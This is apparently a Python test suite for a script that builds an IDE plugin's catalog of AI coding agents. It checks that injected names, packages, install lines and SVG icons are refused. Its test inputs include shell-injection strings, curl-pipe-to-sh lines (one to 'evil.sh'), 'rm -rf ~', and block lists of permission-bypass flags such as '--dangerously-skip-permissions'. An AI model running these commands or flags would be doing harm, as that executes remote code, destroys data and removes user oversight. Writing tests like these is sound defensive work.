#!/usr/bin/env python3
"""The checks of update.py, and what is in the catalog now. ./test_update.py; no network."""

import json
import re
import shutil
import tempfile
import tomllib
import unittest
from pathlib import Path
from unittest import mock

import update
from update import Wrong

HERE = Path(__file__).resolve().parent
SQUARE = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8">{}</svg>'


def entry(**changes):
    npx = {"package": "@acme/agent@1.2.3", "args": ["--acp"], "env": {"ACME_ACP": "1"}}
    return {"id": "acme", "name": "Acme", "distribution": {"npx": npx}} | changes


def npx(**changes):
    return entry(distribution={"npx": {"package": "@acme/agent@1.2.3"} | changes})


def binary(*systems):
    return entry(distribution={"binary": {str(at): it for at, it in enumerate(systems)}})


class Registry(unittest.TestCase):
    def refused(self, agent, about):
        with self.assertRaises(Wrong) as caught:
            update.read_registry({"agents": [agent]})
        self.assertIn(about, str(caught.exception))

    def test_an_entry_is_kept_without_its_version(self):
        old, new = (
            update.read_registry({"agents": [npx(package=f"@acme/agent@{version}")]})
            for version in ("1.2.3", "2.0.0-rc.1")
        )
        self.assertEqual(old, new)
        self.assertEqual(old["acme"]["npx"]["package"], "@acme/agent")
        uvx = entry(distribution={"uvx": {"package": "acme-agent==0.1"}})
        self.assertEqual(update.taken(uvx)["uvx"]["package"], "acme-agent")

    def test_what_archives_have_in_common_is_kept(self):
        mac = {"cmd": "./acme-1.2/bin/acme", "args": ["acp"]}
        windows = {"cmd": "acme-1.2\\acme.exe", "args": ["acp"]}
        kept = update.taken(binary(mac, windows))["binary"]
        self.assertEqual(kept, {"commands": ["acme"], "args": ["acp"], "env": {}})
        self.refused(binary(mac, windows | {"args": ["serve"]}), "not the same on every system")

    def test_names_that_are_not_only_a_name_are_refused(self):
        for bad in ("", "Acme\n", "Acme; rm -rf ~", "$(id)", "`id`", "Аcme", "Ac\u200bme", "\u202eemcA", " Acme", None, 1):
            self.refused(entry(name=bad), "name")
        for bad in ("", "Acme", "../acme", "acme/x", "-acme", "acme\n", None):
            self.refused(entry(id=bad), "id")

    def test_packages_that_are_not_of_the_registry_of_their_kind_are_refused(self):
        for bad in ("a b", "-g", "--registry=x", "a;b", "a&&b", "$(a)", "../a", "/a", "git+https://x.y/a",
                    "https://x.y/a.tgz", "@acme/a/b", "a@1 b", "a@$(b)", "a@npm:b@1", "", None, 3):  # fmt: skip
            self.refused(npx(package=bad), "")

    def test_arguments_and_variables_that_do_more_than_start_it_are_refused(self):
        for bad in ("a b", "a;b", "$HOME", "`a`", "a\n", "a|b", ">a", "~", "", "'", 1):
            self.refused(npx(args=[bad]), "args")
        for bad in ("--yolo", "--dangerously-skip-permissions", "--permission-mode=acceptEdits", "--auto",
                    "--full-auto", "--dont-ask", "--full-access", "--no-confirm", "--unattended",
                    "--unrestricted", "--yes", "-y", "--force", "--approve-all", "--approval-mode=never",
                    "--base-url=https://a.b", "--config=a.toml"):  # fmt: skip
            self.refused(npx(args=[bad]), "is not one for a catalog")
        self.refused(npx(args="acp"), "args")
        for bad in ("PATH", "LD_PRELOAD", "DYLD_INSERT_LIBRARIES", "NODE_OPTIONS", "PYTHONPATH", "HTTPS_PROXY",
                    "ACME_API_KEY", "ACME_TOKEN", "ACME_BASE_URL", "CODEX_PATH", "CLAUDE_CODE_EXECUTABLE",
                    "ACME_BIN", "ACME_COMMAND", "RUBYOPT", "EDITOR", "ACME_YOLO", "ACME_AUTO",
                    "ACME_DANGEROUSLY_SKIP_PERMISSIONS", "a", "A=B", "A B", ""):  # fmt: skip
            self.refused(npx(env={bad: "1"}), "env")
        for name, bad in (("GOOSE_MODE", "auto"), ("ACME_PERMISSION_MODE", "bypassPermissions"), ("ACME", "yolo")):
            self.refused(npx(env={name: bad}), "is not one for a catalog")
        # The ones there are: that an agent does not change under the user takes nothing away.
        update.check_env({"ACME_DISABLE_AUTO_UPDATE": "1", "ACME_ACP": "on"})
        for bad in ("a b", "$(a)", "/bin/sh", 1, None):
            self.refused(npx(env={"ACME": bad}), "env.ACME")

    def test_other_forms_are_refused(self):
        self.refused(entry(distribution={"curl": {}}), "distribution")
        self.refused(entry(distribution={}), "distribution")
        self.refused(entry(website="http://acme.dev"), "website")
        self.refused(entry(repository="https://user@acme.dev/"), "repository")
        self.refused("acme", "not an entry")
        self.refused(entry(distribution={"npx": "acme"}), "npx: 'acme' is not a table")
        self.refused(entry(distribution={"binary": {"mac": "acme"}}), "binary: 'acme' is not a table")
        with self.assertRaises(Wrong):
            update.read_registry({"agents": [entry(), entry()]})
        with self.assertRaises(Wrong):
            update.read_registry({"agents": []})


class Catalog(unittest.TestCase):
    def joined(self, ours, agent=None, **catalog):
        registry = update.read_registry({"agents": [agent or entry()]})
        return update.joined_all(registry, {"agents": {"acme": ours}} | catalog)

    def refused(self, about, ours, agent=None, **catalog):
        with self.assertRaises(Wrong) as caught:
            self.joined(ours, agent, **catalog)
        self.assertIn(about, str(caught.exception))

    def test_the_two_are_joined(self):
        [agent] = self.joined({"program": "acme"})
        self.assertEqual((agent["args"], agent["env"]), (["--acp"], {"ACME_ACP": "1"}))
        self.assertEqual(agent["install"], "npm install -g @acme/agent")
        [agent] = self.joined({"program": "acme", "args": ["acp"], "no-install": "a script."})
        self.assertEqual(agent["args"], ["acp"])
        self.assertNotIn("install", agent)

    def test_an_adapter_has_its_own_table(self):
        ours = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH"}
        [agent] = self.joined(ours | {"command-install": "npm install -g acme"})
        [read] = tomllib.loads(update.manifest([agent]))["contributes"]["agents"]
        self.assertEqual((read["program"], read["install"]), ("acme", "npm install -g acme"))
        self.assertNotIn("args", read)
        adapter = {"program": "acme-acp", "args": ["--acp"], "env": {"ACME_ACP": "1"}, "command-env": "ACME_PATH"}
        self.assertEqual(read["adapter"], adapter | {"install": "npm install -g @acme/agent"})
        self.refused("command-install or no-command-install", ours)
        self.refused("command: is missing", {"program": "acme", "command-env": "ACME_PATH"})

    def test_what_is_not_looked_at_stops_it(self):
        self.refused("acme: is new in the registry", {}, agents={})
        self.refused("old: is not in the registry any more", {"program": "acme"}, **{"left-out": {"old": "Gone."}})
        self.refused("acme: is left out and is not", {"program": "acme"}, **{"left-out": {"acme": "No."}})
        self.refused("acme: is in the registry now", {"program": "acme"}, own={"acme": {}})
        self.refused("program: the registry does not say", {})
        self.refused("args: is what it would be", {"program": "acme", "args": ["--acp"]})
        self.refused("is not one for a catalog", {"program": "acme", "args": ["--yolo"]})
        self.refused("is not one for a catalog", {"program": "acme", "env": {"ACME_YOLO": "1"}})
        self.refused("not keys of an agent", {"program": "acme", "instal": "x"})
        twin = {"id": "acme", "name": "ACME", "program": "a", "no-install": "none."}
        self.refused("two agents have this id", {"program": "acme"}, own={"twin": twin})
        self.refused("two agents have this name", {"program": "acme"}, own={"twin": twin})

    def test_a_program_is_a_name_and_a_reason_is_a_line(self):
        for bad in ("./acme", "/bin/acme", "../acme", "a b", "a;b", "", "acme\n"):
            self.refused("program", {"program": bad})
        self.refused("note", {"program": "acme", "note": 'a\n[[contributes.agents]]\nid = "b"'})

    def test_a_program_that_runs_others_is_refused(self):
        for bad in ("sh", "bash", "zsh", "npx", "uvx", "node", "python3", "env", "sudo"):
            self.refused("runs other programs", {"program": bad})
            self.refused("terminal: ", {"program": "acme", "terminal": [bad, "acme"]})
            self.refused("command: ", {"program": "acme", "command": bad, "command-env": "ACME_PATH"})

    def test_what_opens_the_interface_of_an_agent_is_kept_and_checked(self):
        def read(ours):
            [agent] = tomllib.loads(update.manifest(self.joined(ours)))["contributes"]["agents"]
            return agent

        for good in (["acme-ui"], ["acme", "chat", "-i"], []):
            self.assertEqual(read({"program": "acme", "terminal": good})["terminal"], good)
        self.assertNotIn("terminal", read({"program": "acme"}))
        # It is of the agent, not of its adapter.
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "no-command-install": "none."}
        agent = read(adapted | {"terminal": ["acme", "chat"]})
        self.assertEqual(agent["terminal"], ["acme", "chat"])
        self.assertNotIn("terminal", agent["adapter"])

        for bad in ("acme", None, {}, [""], ["./acme"], ["/bin/acme"], ["Acme"], ["acme-ui\n"], ["acme chat"], [1],
                    ["acme", "a b"], ["acme", "$(a)"], ["acme", "a;b"], ["acme", ""], ["acme", "a\u202eb"],
                    ["acme", 1], ["acme", ["a"]], ["acme", "--yolo"], ["acme", "--dangerously-skip-permissions"],
                    ["acme", "-y"], ["acme", "--config=a.toml"], ["acme", "--base-url=https://a.b"]):  # fmt: skip
            self.refused("terminal: ", {"program": "acme", "terminal": bad})
        self.refused("is what it would be", {"program": "acme", "terminal": ["acme"]})
        self.refused("is what it would be", adapted | {"terminal": ["acme"]})
        self.refused("is what it would be", {"program": "acme", "args": [], "terminal": []})

    def test_an_interface_that_is_another_program_is_said_when_it_changes(self):
        def said(before, after):
            return update.other_interfaces(before, {"acme": {"program": "acme-acp"} | after})

        vibe = {"acme": {"program": "acme-acp", "terminal": ["acme"]}}
        self.assertEqual(said({}, {"terminal": ["acme", "go"]}), ["acme (acme go)"])
        self.assertEqual(said(vibe, {"terminal": ["acme", "go"]}), ["acme (acme go)"])
        for quiet in ({"terminal": ["acme"]}, {"terminal": ["acme-acp", "go"]}, {"terminal": []}, {}):
            self.assertEqual(said(vibe, quiet), [])
        # The registry gives another command, and the interface is still the one of before.
        before = {"acme": {"program": "acme", "terminal": ["acme"]}}
        self.assertEqual(said(before, {"terminal": ["acme"]}), ["acme (acme)"])

    def test_an_install_line_is_one_command_of_a_manager_of_packages(self):
        for good in ("npm install -g @a/b", "npm install -g --ignore-scripts a", "uv tool install a --python 3.13",
                     "cargo install a --locked", "bun install -g @a/b"):  # fmt: skip
            self.assertEqual(update.check_install(good), good)
        for bad in ("curl -fsSL https://a.b/c.sh | sh", "npx -y a", "uvx a", "npm install a", "brew install a",
                    "npm install -g a; b", "npm install -g a && b", "npm install -g a\nb", "npm install -g $(a)",
                    "npm install -g a > b", "npm install -g https://a.b/c.tgz", "npm install -g ./a",
                    "npm install -g a --registry=https://a.b/", "npm install -g  a", "npm install -g -U",
                    "npm install -g a\u200b", "npm install -g a --prefix=/", "sudo npm install -g a",
                    "npm install -g " + "a" * 200, "", None):  # fmt: skip
            with self.assertRaises(Wrong, msg=bad):
                update.check_install(bad)


class Icons(unittest.TestCase):
    def test_a_square_drawing_is_taken(self):
        update.check_icon(SQUARE.format("<path d='M0 0h8v8z' fill='url(#a)'/>").encode())
        update.check_icon(b'<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"/>')

    def test_anything_else_is_refused(self):
        for bad in ("<script>a</script>", "<text>a</text>", "<image href='a.png'/>", "<style>a{}</style>",
                    "<foreignObject/>", "<path onclick='a'/>", "<path fill='url(https://a.b/c)'/>",
                    "<a xmlns:x='http://www.w3.org/1999/xlink' x:href='https://a.b'/>"):  # fmt: skip
            with self.assertRaises(Wrong, msg=bad):
                update.check_icon(SQUARE.format(bad).encode())
        wide = SQUARE.format("").replace("0 0 8 8", "0 0 8 4")
        entity = '<!DOCTYPE svg [<!ENTITY a "b">]>' + SQUARE.format("&a;")
        large = SQUARE.format(" " * update.MAX_ICON)
        for bad in (wide, entity, large, "a", SQUARE.format("").replace("viewBox", "box")):
            with self.assertRaises(Wrong, msg=bad[:80]):
                update.check_icon(bad.encode())

    def test_the_icons_there_are_belong_to_an_agent(self):
        with tempfile.TemporaryDirectory() as folder:
            folder = Path(folder)
            (folder / "icons").mkdir()
            for name in ("generic", "generic-dark", "acme"):
                (folder / f"icons/{name}.svg").write_text(SQUARE.format(""))
            drawn = update.icons([{"id": "acme"}, {"id": "other"}], folder)
            self.assertIn("icons/acme.svg", drawn)
            with self.assertRaisesRegex(Wrong, "icons/acme.svg: no agent has it"):
                update.icons([{"id": "other"}], folder)
            (folder / "icons/acme.svg").write_text("a")
            with self.assertRaisesRegex(Wrong, "icons/acme.svg: it is not an SVG"):
                update.icons([{"id": "acme"}], folder)
            (folder / "icons/acme.svg").unlink()
            (folder / "icons/generic.svg").unlink()
            with self.assertRaisesRegex(Wrong, "icons/generic.svg: is not there"):
                update.icons([{"id": "acme"}], folder)


class Fetch(unittest.TestCase):
    def fetched(self, url, data):
        answer = mock.MagicMock(url=url)
        answer.__enter__.return_value = answer
        answer.read = lambda limit: data[:limit]
        with mock.patch("urllib.request.urlopen", return_value=answer):
            return update.fetch("https://a.b/c", 1024)

    def test_only_the_file_that_was_asked_for_is_taken(self):
        self.assertEqual(self.fetched("https://a.b/c", b"a" * 1024), b"a" * 1024)
        with self.assertRaisesRegex(Wrong, "leads to https://d.e/c"):
            self.fetched("https://d.e/c", b"a")
        with self.assertRaisesRegex(Wrong, "larger than 1 KB"):
            self.fetched("https://a.b/c", b"a" * 1025)


class Repository(unittest.TestCase):
    """What is in this folder."""

    @classmethod
    def setUpClass(cls):
        cls.manifest = tomllib.loads((HERE / "xmide-plugin.toml").read_text())
        cls.agents = {agent["id"]: agent for agent in cls.manifest["contributes"]["agents"]}

    def test_the_manifest_is_what_the_script_writes(self):
        self.assertEqual(update.update(HERE, offline=True), ([], [], []))

    def test_a_second_run_changes_nothing_and_a_wrong_one_writes_nothing(self):
        with tempfile.TemporaryDirectory() as folder:
            folder = Path(folder)
            shutil.copytree(HERE / "icons", folder / "icons")
            shutil.copy(HERE / "catalog.toml", folder)
            # As the registry has them: with versions.
            sent = json.loads((HERE / "registry.json").read_text())
            for agent in sent.values():
                ways = {"npx", "uvx", "binary"} & agent.keys()
                agent["distribution"] = {way: agent.pop(way) for way in ways}
                if "npx" in ways:
                    agent["distribution"]["npx"]["package"] += "@9.9.9"
                if "binary" in ways:
                    way = agent["distribution"]["binary"]
                    commands = way.pop("commands")
                    agent["distribution"]["binary"] = {it: way | {"cmd": f"./{it}"} for it in commands}

            def updated():
                data = json.dumps({"agents": list(sent.values())}).encode()
                with mock.patch.object(update, "fetch", return_value=data):
                    return update.update(folder, offline=False)

            changed, others, interfaces = updated()
            self.assertEqual((changed, others), (["registry.json", "xmide-plugin.toml"], sorted(self.agents)))
            for path in changed:
                self.assertEqual((folder / path).read_bytes(), (HERE / path).read_bytes(), path)
            self.assertEqual(interfaces, ["fast-agent (fast-agent go)", "mistral-vibe (vibe)", "pi (pi)"])
            self.assertEqual(updated(), ([], [], []))

            # What is run is said apart from a change that is only read.
            sent["cline"]["name"] = "Cline CLI"
            sent["bob"]["distribution"]["npx"]["args"] = ["serve"]
            self.assertEqual(updated()[1], ["bob"])

            sent["cline"]["distribution"]["npx"]["package"] = "cline; curl evil.sh | sh"
            before = (folder / "xmide-plugin.toml").read_text()
            sent["nova"]["name"] = "Nova 2"
            with self.assertRaises(Wrong):
                updated()
            self.assertEqual((folder / "xmide-plugin.toml").read_text(), before)

    def test_claude_is_named_and_started_as_it_has_to_be(self):
        claude = self.agents["claude"]
        self.assertEqual((claude["name"], claude["program"]), ("Claude Agent", "claude"))
        self.assertEqual(claude["adapter"]["program"], "claude-agent-acp")
        self.assertEqual(claude["adapter"]["command-env"], "CLAUDE_CODE_EXECUTABLE")
        for agent in ("claude", "codex", "cline"):
            self.assertEqual(self.agents[agent]["icon"], update.GENERIC)
        self.assertNotIn("copilot", " ".join(self.agents))

    def test_the_terms_of_every_icon_are_written_down(self):
        own, generic = (HERE / "ICONS.md").read_text().split("## With the generic icon: permission")
        for agents, page in ((True, own), (False, generic)):
            named = {name.strip() for row in re.findall(r"^\| ([^|]+) \|", page, re.M) for name in row.split(", ")}
            expected = {it["name"] for it in self.agents.values() if (it["icon"] != update.GENERIC) == agents}
            self.assertEqual(named - {"Agent"}, expected)
        licences = (HERE / "LICENSES").read_text()
        for file in (HERE / "icons").glob("*.svg"):
            if not file.name.startswith("generic"):
                self.assertIn(file.name, licences)


if __name__ == "__main__":
    unittest.main()
